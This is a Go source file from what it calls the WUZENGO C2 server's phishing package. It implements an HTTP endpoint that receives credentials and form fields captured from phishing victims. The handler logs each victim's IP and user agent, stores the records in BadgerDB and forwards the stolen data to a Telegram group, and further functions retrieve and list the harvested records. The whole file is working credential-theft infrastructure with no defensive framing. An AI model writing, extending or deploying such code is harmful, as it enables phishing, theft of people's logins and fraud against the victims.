// Package phishing provides phishing kit functionality for the WUZENGO C2 server.
package phishing

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"time"

	"github.com/dgraph-io/badger/v4"
	"github.com/gin-gonic/gin"
	"github.com/rs/zerolog/log"
	"wuzengo/internal/c2"
	"wuzengo/pkg/models"
)

const phishPrefix = "phish:"

// ExfilHandler handles phishing exfiltration requests.
type ExfilHandler struct {
	registry c2.Registry
	bot      c2.BotInterface
	db       *badger.DB
}

// NewExfilHandler creates a new ExfilHandler.
func NewExfilHandler(registry c2.Registry, bot c2.BotInterface, db *badger.DB) *ExfilHandler {
	return &ExfilHandler{
		registry: registry,
		bot:      bot,
		db:       db,
	}
}

// HandlePhishExfil handles POST /api/v1/phish/exfil requests.
func (h *ExfilHandler) HandlePhishExfil(c *gin.Context) {
	var exfil models.PhishExfil
	if err := c.ShouldBindJSON(&exfil); err != nil {
		log.Error().Err(err).Msg("failed to bind phish exfil json")
		c.JSON(http.StatusBadRequest, gin.H{"error": "invalid json"})
		return
	}

	exfil.Timestamp = time.Now().Unix()
	exfil.IP = c.ClientIP()
	exfil.UserAgent = c.Request.UserAgent()

	// Store in BadgerDB with key: phish:<timestamp>:<target>
	key := fmt.Sprintf("%s%d:%s", phishPrefix, exfil.Timestamp, exfil.Target)
	data, err := json.Marshal(exfil)
	if err != nil {
		log.Error().Err(err).Msg("failed to marshal phish exfil")
	} else {
		if err := h.db.Update(func(txn *badger.Txn) error {
			return txn.Set([]byte(key), data)
		}); err != nil {
			log.Error().Err(err).Str("key", key).Msg("failed to store phish exfil in BadgerDB")
		}
	}

	// Forward to Telegram main group
	message := "🎣 Phishing Exfil: " + exfil.Target + "\n"
	for k, v := range exfil.Fields {
		message += k + ": " + v + "\n"
	}
	message += "IP: " + exfil.IP + "\n"
	message += "UA: " + exfil.UserAgent

	if err := h.bot.SendToMainGroup(message); err != nil {
		log.Error().Err(err).Msg("failed to send phish exfil to Telegram")
	}

	c.JSON(http.StatusOK, gin.H{"success": true})
}

// GetPhishExfil retrieves a phishing exfiltration record by key.
func (h *ExfilHandler) GetPhishExfil(ctx context.Context, key string) (*models.PhishExfil, error) {
	var exfil models.PhishExfil
	err := h.db.View(func(txn *badger.Txn) error {
		item, err := txn.Get([]byte(key))
		if err != nil {
			return err
		}
		return item.Value(func(val []byte) error {
			return json.Unmarshal(val, &exfil)
		})
	})
	if err != nil {
		return nil, err
	}
	return &exfil, nil
}

// ListPhishExfils lists all phishing exfiltration records.
func (h *ExfilHandler) ListPhishExfils(ctx context.Context) ([]*models.PhishExfil, error) {
	var exfils []*models.PhishExfil
	err := h.db.View(func(txn *badger.Txn) error {
		opts := badger.DefaultIteratorOptions
		opts.Prefix = []byte(phishPrefix)
		it := txn.NewIterator(opts)
		defer it.Close()

		for it.Rewind(); it.Valid(); it.Next() {
			item := it.Item()
			err := item.Value(func(val []byte) error {
				var exfil models.PhishExfil
				if err := json.Unmarshal(val, &exfil); err != nil {
					return err
				}
				exfils = append(exfils, &exfil)
				return nil
			})
			if err != nil {
				return err
			}
		}
		return nil
	})
	return exfils, err
}
